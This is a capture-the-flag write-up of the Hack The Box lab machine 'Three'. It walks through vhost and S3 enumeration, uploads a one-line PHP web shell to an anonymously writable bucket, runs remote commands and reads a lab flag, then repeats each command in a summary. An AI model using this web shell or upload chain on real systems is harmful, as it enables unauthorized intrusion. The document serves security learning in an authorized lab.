# Three-HackTheBox-Cybersecurity-Learning-Journey
I solved Three on Hack The Box! 

# Three — Hack The Box Writeup

> Platform: Hack The Box
> Difficulty: Easy
> OS: Linux
> Skills: Enumeration, Virtual Hosts, AWS S3, Web Shell Upload, Remote Code Execution

---

# 📌 Machine Information

| Field        | Value          |
| ------------ | -------------- |
| Machine Name | Three          |
| IP Address   | 10.129.227.248 |
| OS           | Linux          |
| Difficulty   | Easy           |

---

# 🛠️ Tools Used

* Nmap
* Gobuster
* AWS CLI
* Curl
* Netcat
* Python HTTP Server

---

# 🔍 Enumeration

## Nmap Scan

```bash
sudo nmap -sV 10.129.227.248
```

### Open Ports

| Port | Service |
| ---- | ------- |
| 22   | SSH     |
| 80   | HTTP    |

---

# 🌐 Web Enumeration

Visiting the target IP in the browser revealed a static website.

The source code referenced:

```text
/action_page.php
```

This indicates that the backend uses PHP.

Additionally:

```text
/index.php
```

confirmed PHP was enabled.

An email address on the page revealed the domain:

```text
thetoppers.htb
```

Add it to `/etc/hosts`:

```bash
echo "10.129.227.248 thetoppers.htb" | sudo tee -a /etc/hosts
```

---

# 🔎 Virtual Host Enumeration

Use Gobuster to enumerate subdomains:

```bash
gobuster vhost -u http://thetoppers.htb \
-w ~/Downloads/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
--append-domain \
--exclude-length 306
```

### Discovered Subdomain

```text
s3.thetoppers.htb
```

Add it to `/etc/hosts`:

```bash
echo "10.129.227.248 s3.thetoppers.htb" | sudo tee -a /etc/hosts
```

Visiting:

```text
http://s3.thetoppers.htb
```

Returned:

```json
{"status": "running"}
```

---

# ☁️ AWS S3 Enumeration

The discovered service was an S3-compatible object storage service.

List buckets:

```bash
aws --endpoint-url http://s3.thetoppers.htb s3 ls
```

List bucket contents:

```bash
aws --endpoint-url http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
```

### Discovered Files

```text
index.php
.htaccess
images/
```

This indicated that the S3 bucket was serving as the website webroot.

---

# 💀 Gaining Remote Code Execution

Create a PHP web shell:

```bash
cat > shell.php << EOF
<?php system($_GET["cmd"]); ?>
EOF
```

Upload the shell:

```bash
aws s3 cp shell.php s3://thetoppers.htb/ \
--no-sign-request \
--endpoint-url http://s3.thetoppers.htb
```

---

# ⚡ Command Execution

Execute commands through the uploaded shell:

```bash
curl "http://thetoppers.htb/shell.php?cmd=whoami"
```

Output:

```text
www-data
```

Check current directory:

```bash
curl "http://thetoppers.htb/shell.php?cmd=pwd"
```

Output:

```text
/var/www/html
```

---

# 🚩 Finding the Flag

Search for the flag:

```bash
curl "http://thetoppers.htb/shell.php?cmd=find+/+-name+flag.txt+2>/dev/null"
```

Output:

```text
/var/www/flag.txt
```

Read the flag:

```bash
curl "http://thetoppers.htb/shell.php?cmd=cat+/var/www/flag.txt"
```

Flag:

```text
a980d99281a28d638ac68b9bf9453c2b
```

---

# 🧠 Key Takeaways

* Virtual host enumeration can expose hidden services.
* S3 buckets should never allow anonymous write access.
* Misconfigured cloud storage can lead directly to Remote Code Execution.
* PHP web shells remain extremely effective when upload restrictions are absent.

---

# 📚 Commands Summary

## Hosts File

```bash
echo "10.129.227.248 thetoppers.htb" | sudo tee -a /etc/hosts

echo "10.129.227.248 s3.thetoppers.htb" | sudo tee -a /etc/hosts
```

## Nmap

```bash
sudo nmap -sV 10.129.227.248
```

## Gobuster

```bash
gobuster vhost -u http://thetoppers.htb \
-w ~/Downloads/SecLists/Discovery/DNS/subdomains-top1million-5000.txt \
--append-domain \
--exclude-length 306
```

## AWS S3

```bash
aws --endpoint-url http://s3.thetoppers.htb s3 ls

aws --endpoint-url http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
```

## Upload Web Shell

```bash
cat > shell.php << EOF
<?php system($_GET["cmd"]); ?>
EOF

aws s3 cp shell.php s3://thetoppers.htb/ \
--no-sign-request \
--endpoint-url http://s3.thetoppers.htb
```

## RCE

```bash
curl "http://thetoppers.htb/shell.php?cmd=whoami"

curl "http://thetoppers.htb/shell.php?cmd=pwd"
```

## Find Flag

```bash
curl "http://thetoppers.htb/shell.php?cmd=find+/+-name+flag.txt+2>/dev/null"
```

## Read Flag

```bash
curl "http://thetoppers.htb/shell.php?cmd=cat+/var/www/flag.txt"
```

---

# ✅ Pwned

```text
Machine: Three
Status: Owned
```
# Disclaimer

This repository is intended for educational purposes only.

All techniques, tools, and methodologies demonstrated in this writeup were performed inside a legal and authorized lab environment provided by Hack The Box. Do not attempt to use these techniques against systems or networks without explicit permission.

The author is not responsible for any misuse or damage caused by the information contained in this repository.
My LinkedIn link: [https://www.linkedin.com/feed/update/urn:li:activity:7462529155298037760/]
[https://labs.hackthebox.com/achievement/machine/3398529/489]
 #HackTheBox #HTB #CyberSecurity #EthicalHacking #InfoSec #PenTesting
